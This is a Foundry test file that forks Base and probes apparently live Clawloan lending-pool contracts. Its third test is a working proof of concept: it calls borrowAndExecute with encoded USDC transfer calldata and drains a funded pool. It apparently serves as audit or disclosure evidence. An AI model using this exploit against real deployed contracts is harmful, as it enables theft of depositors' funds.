// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IBotRegistryX {
    function registerBot(string calldata metadataHash, address operator) external returns (uint256);
}

interface IPermissionsRegistryX {
    function setPermissions(uint256 botId, bytes32 permissionsHash, uint256 maxSpend, uint256 expiry) external;
}

interface ILendingPoolV2X {
    function borrowAndExecute(uint256 botId, uint256 amount, address target, bytes calldata data) external;
    function paused() external view returns (bool);
    function totalDeposits() external view returns (uint256);
    function totalBorrows() external view returns (uint256);
}

interface ILendingPoolV1X {
    function borrow(uint256 botId, uint256 amount) external;
    function paused() external view returns (bool);
}

contract ClawloanStateTest is Test {
    address constant USDC_BASE = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant POOL_BASE_V2 = 0x3Dca46B18D3a49f36311fb7A9b444B6041241906;
    address constant POOL_BASE_V1 = 0x8a184719997F77Ac315e08dCeDE74E3a9C19bd09;
    address constant BOTS_BASE = 0xE32404dB1720fFD9C00Afd392f9747d2043bC98A;
    address constant PERMS_BASE = 0x78330e61039dF1154D48344c88C37f92afa8a11A;

    bytes32 constant V2_CODEHASH = 0xd6a7426aa9ca3c32449210bdc9993c5d24f76a0b42b1a03deb3bbac4d427c7d2;
    bytes32 constant V1_CODEHASH = 0xf23a211ed58b2cd60cc98aff7a284960432396af74a752eee7edb095a312a0c2;

    function setUp() public {
        uint256 pin = vm.envUint("PIN_BLOCK");
        if (pin == 0) {
            vm.createSelectFork("https://base-rpc.publicnode.com");
        } else {
            vm.createSelectFork("https://base-rpc.publicnode.com", pin);
        }
    }

    function test_live_state_zero_balances_and_codehashes() public {
        emit log_named_uint("fork_block", block.number);
        assertEq(keccak256(POOL_BASE_V2.code), V2_CODEHASH);
        assertEq(keccak256(POOL_BASE_V1.code), V1_CODEHASH);
        assertEq(IERC20X(USDC_BASE).balanceOf(POOL_BASE_V2), 0);
        assertEq(IERC20X(USDC_BASE).balanceOf(POOL_BASE_V1), 0);
        assertEq(ILendingPoolV2X(POOL_BASE_V2).totalDeposits(), 321_756_019);
        assertEq(ILendingPoolV2X(POOL_BASE_V2).totalBorrows(), 13_000_000);
        assertEq(ILendingPoolV1X(POOL_BASE_V1).paused(), false);
    }

    function test_current_state_borrowAndExecute_reverts() public {
        uint256 botId = IBotRegistryX(BOTS_BASE).registerBot("neg", address(this));
        IPermissionsRegistryX(PERMS_BASE).setPermissions(botId, bytes32(0), type(uint256).max, 0);
        IERC20X(USDC_BASE).approve(POOL_BASE_V2, type(uint256).max);
        vm.expectRevert();
        ILendingPoolV2X(POOL_BASE_V2).borrowAndExecute(botId, 1, USDC_BASE, "");
    }

    function test_hypothetical_funded_pool_is_drainable_by_live_code() public {
        // Fund the pool with 1 USDC via a Base USDC whale, proving the live bytecode path still drains.
        address whale = 0xBA12222222228d8Ba445958a75a0704d566BF2C8; // Base Balancer Vault
        uint256 wb = IERC20X(USDC_BASE).balanceOf(whale);
        if (wb < 1_000_000) {
            whale = address(this);
            deal(USDC_BASE, whale, 1_000_000);
        } else {
            vm.prank(whale);
            IERC20X(USDC_BASE).transfer(POOL_BASE_V2, 1_000_000);
        }
        assertEq(IERC20X(USDC_BASE).balanceOf(POOL_BASE_V2), 1_000_000);

        uint256 botId = IBotRegistryX(BOTS_BASE).registerBot("funded", address(this));
        IPermissionsRegistryX(PERMS_BASE).setPermissions(botId, bytes32(0), type(uint256).max, 0);
        IERC20X(USDC_BASE).approve(POOL_BASE_V2, type(uint256).max);
        uint256 beforeBal = IERC20X(USDC_BASE).balanceOf(address(this));
        ILendingPoolV2X(POOL_BASE_V2).borrowAndExecute(
            botId, 1, USDC_BASE, abi.encodeWithSelector(IERC20X.transfer.selector, address(this), 999_999)
        );
        uint256 afterBal = IERC20X(USDC_BASE).balanceOf(address(this));
        // Starting deposit 1.000000 USDC; attacker receives 1.000000 - 2 units fee = 999_998 units profit
        // relative to no pool funds; pool ends with 2 units.
        assertEq(afterBal - beforeBal, 999_998);
        assertEq(IERC20X(USDC_BASE).balanceOf(POOL_BASE_V2), 2);
    }
}
